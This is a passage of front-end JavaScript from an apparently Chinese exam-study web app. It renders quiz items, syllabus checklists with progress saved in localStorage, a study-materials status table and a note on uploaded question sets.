      return '<div class="finq"><div class="fq-t"><i>' + (qi + 1 < 10 ? "0" : "") + (qi + 1) + "</i>" + esc(q.q) + "</div>" +
        '<div class="fq-opts">' + opts + "</div>" + why + "</div>";
    }).join("");

    var links = (s.links || []).map(function (l) {
      if (l.doc) return '<button class="finlnk doc" data-fdoc="' + esc(l.doc) + '">' + esc(l.t) + "<i>站内读全文</i></button>";
      if (l.note) return '<span class="finlnk note">' + esc(l.t) + "</span>";
      return '<a class="finlnk" href="' + ldHref(esc(l.href)) + '">' + esc(l.t) + " →</a>";
    }).join("");

    host.innerHTML = head +
      '<div class="fingrid"><div>' + left + "</div><div>" + right +
      '<div class="finlinks">' + links + "</div></div></div>";

    if (!host._bound) {
      host._bound = true;
      host.addEventListener("click", function (e) {
        var s2 = FIN[FIN_CUR];
        if (!s2) return;
        var st2 = finOf(s2.key);
        var rb = e.target.closest ? e.target.closest("[data-freset]") : null;
        if (rb) {
          if (rb.getAttribute("data-freset") === "q") st2.q = {};
          else { st2.p = {}; st2.q = {}; }
          finPut(s2.key, st2);
          renderFinTabs(); renderFinBody();
          return;
        }
        var db = e.target.closest ? e.target.closest("[data-fdoc]") : null;
        if (db) {
          var did = db.getAttribute("data-fdoc");
          if (window.__LD_OPEN_DOC) window.__LD_OPEN_DOC(did);
          return;
        }
        var pt = e.target.closest ? e.target.closest("[data-fk]") : null;
        if (pt) {
          var k = pt.getAttribute("data-fk");
          st2.p[k] = !st2.p[k];
          finPut(s2.key, st2);
          pt.classList.toggle("on", !!st2.p[k]);
          renderFinTabs(); refreshFinHead(s2);
          return;
        }
        var ob = e.target.closest ? e.target.closest("[data-fqo]") : null;
        if (ob) {
          var qi = parseInt(ob.getAttribute("data-fqi"), 10);
          var oi = parseInt(ob.getAttribute("data-fqo"), 10);
          if (typeof st2.q[qi] === "number") return;
          st2.q[qi] = oi;
          finPut(s2.key, st2);
          renderFinTabs(); renderFinBody();
        }
      });
    }
  }

  function refreshFinHead(s) {
    var host = document.getElementById("finBody");
    if (!host) return;
    var st = finOf(s.key);
    var tot = finPtsTotal(s), done = finPtsDone(s, st);
    var bar = host.querySelector(".finbar i");
    if (bar) bar.style.width = (tot ? Math.round(done / tot * 100) : 0) + "%";
    var lab = host.querySelector(".finhead span b");
    if (lab) lab.textContent = done;
  }

  /* ---------------- 二、赛项大纲（官方考纲 93 知识点） ---------------- */
  var SYL = (DATA && DATA.syllabus) || null;
  var SYL_KEY = "ld.syl.v1";
  var sylCur = 0, sylEx = 0;
  function sylExam() { return SYL && SYL.exams ? SYL.exams[sylEx] : SYL; }

  function readSyl() {
    try { return JSON.parse(localStorage.getItem(SYL_KEY) || "{}") || {}; } catch (e) { return {}; }
  }
  function sylOf(k) { var d = readSyl(); return d[(sylExam().key || "") + ":" + k] || {}; }
  function sylPut(k, v) {
    var d = readSyl(); d[(sylExam().key || "") + ":" + k] = v;
    try { localStorage.setItem(SYL_KEY, JSON.stringify(d)); } catch (e) {}
  }

  function renderSylExams() {
    var host = document.getElementById("sylExams");
    if (!host || !SYL || !SYL.exams || SYL.exams.length < 2) return;
    host.innerHTML = SYL.exams.map(function (e, i) {
      var got = 0;
      (e.modules || []).forEach(function (m) {
        var st = readSyl()[(e.key || "") + ":" + m.key] || {};
        got += Object.keys(st).filter(function (k) { return st[k]; }).length;
      });
      return '<button class="' + (i === sylEx ? "on" : "") + '" data-syex="' + i + '">' +
        esc(e.meta.name.replace(/ · .*/, "")) + "<small>" + got + "/" + e.meta.total + "</small></button>";
    }).join("");
    if (!host._bound) {
      host._bound = true;
      host.addEventListener("click", function (e) {
        var b = e.target.closest ? e.target.closest("[data-syex]") : null;
        if (!b) return;
        sylEx = parseInt(b.getAttribute("data-syex"), 10) || 0;
        sylCur = 0;
        renderSylExams(); renderSylTabs(); renderSylBody();
      });
    }
  }

  function renderSylTabs() {
    var host = document.getElementById("sylTabs");
    var S = sylExam();
    if (!host || !S) return;
    host.innerHTML = S.modules.map(function (m, i) {
      var st = sylOf(m.key), got = Object.keys(st).filter(function (k) { return st[k]; }).length;
      return '<button class="' + (i === sylCur ? "on" : "") + '" data-sy="' + i + '">' +
        esc(m.name) + '<small>' + got + "/" + m.count + " · 占 " + m.weight + "</small></button>";
    }).join("");
    if (!host._bound) {
      host._bound = true;
      host.addEventListener("click", function (e) {
        var b = e.target.closest ? e.target.closest("[data-sy]") : null;
        if (!b) return;
        sylCur = parseInt(b.getAttribute("data-sy"), 10) || 0;
        renderSylTabs(); renderSylBody();
      });
    }
  }

  function renderSylBody() {
    var host = document.getElementById("sylBody");
    var S = sylExam();
    if (!host || !S) return;
    var m = S.modules[sylCur];
    if (!m) { host.innerHTML = ""; return; }
    var st = sylOf(m.key);
    var got = Object.keys(st).filter(function (k) { return st[k]; }).length;
    var body = m.cats.map(function (c, ci) {
      var rows = c.items.map(function (it, ii) {
        var k = ci + "-" + ii, on = !!st[k];
        return '<div class="sylrow' + (on ? " on" : "") + '" data-sk="' + k + '">' +
          '<span class="bx"></span><span class="txt"><b>' + esc(it.n) + "</b><span>" + esc(it.d) + "</span></span></div>";
      }).join("");
      return '<div class="sylcat"><h4>' + esc(c.name) + "<i>" + c.items.length + " 条</i></h4>" + rows + "</div>";
    }).join("");
    host.innerHTML = '<div class="sylhead"><span class="n">' + esc(S.meta.name) +
      " · 本科 " + got + " / " + m.count + " 个知识点</span>" +
      '<button class="lb-btn" data-syrst="1" style="border:1px solid var(--line);background:#fff;border-radius:7px;padding:5px 12px;font-size:12.5px;color:var(--sub);cursor:pointer">清空本科</button></div>' + body;
    if (!host._bound) {
      host._bound = true;
      host.addEventListener("click", function (e) {
        var r = e.target.closest ? e.target.closest("[data-sk]") : null;
        if (r) {
          var SS = sylExam(), mm = SS.modules[sylCur], s2 = sylOf(mm.key), k2 = r.getAttribute("data-sk");
          s2[k2] = !s2[k2];
          sylPut(mm.key, s2);
          r.classList.toggle("on", !!s2[k2]);
          var n = document.querySelector("#sylBody .sylhead .n");
          if (n) {
            var c2 = Object.keys(s2).filter(function (x) { return s2[x]; }).length;
            n.textContent = SS.meta.name + " · 本科 " + c2 + " / " + mm.count + " 个知识点";
          }
          renderSylTabs();
          renderSylExams();
          return;
        }
        var rs = e.target.closest ? e.target.closest("[data-syrst]") : null;
        if (rs) {
          sylPut(sylExam().modules[sylCur].key, {});
          renderSylTabs(); renderSylBody(); renderSylExams();
        }
      });
    }
  }

  function renderSylAudit() {
    var host = document.getElementById("sylAudit");
    var A = (DATA && DATA.examAudit) || null;
    if (!host || !A) return;
    var rows = A.items.map(function (x) {
      var done = x.status.indexOf("已拆成") === 0 || x.status.indexOf("扫描件") === 0;
      return "<tr><td>" + esc(x.n) + "</td><td>" + Math.round(x.chars / 1000) + "k</td><td>" +
        (done ? '<span style="color:#0d6b45">结构化</span>' : "可搜") + "</td><td>" + esc(x.status) + "</td></tr>";
    }).join("");
    host.innerHTML = "<details><summary>云库考试类资料台账：" + A.items.length +
      " 份（点开看每份到哪一步了）</summary><table><thead><tr><th>文件</th><th>字数</th><th>状态</th><th>做到哪一步</th></tr></thead><tbody>" +
      rows + "</tbody></table></details>";
  }

  function renderUplNote() {
    var host = document.getElementById("uplNote");
    var S = (DATA && DATA.sets) || null;
    if (!host || !S || !S.length) return;
    host.innerHTML = "<b>对话资源里传上来的文件，已入库的不再另挂外链：</b><br>" + S.map(function (s) {
      var st = s.stats || {};
      return "· " + esc(s.name) + "（" + esc(s.source || "") + "，" + (s.uploaded || "") +
        " 上传）→ 已拆成 <b>" + (st.n || 0) + "</b> 题（选 " + (st.s || 0) + " / 多选 " + (st.m || 0) +
        " / 判断 " + (st.j || 0) + "），<a href=\"" + ldHref("#bank") + "\">在题库里当独立一套练 →</a>";
    }).join("<br>");
  }

  /* ---------------- 三、启动 ---------------- */
  renderPlat();
  renderLabList();
  renderBrief();
  initLab();
  renderFinTabs();
  renderFinBody();
  renderSylExams();
  renderSylTabs();
  renderSylBody();
  renderSylAudit();
  renderUplNote();
  window.__LD_PLAT_REFRESH = function () { renderPlat(); };
};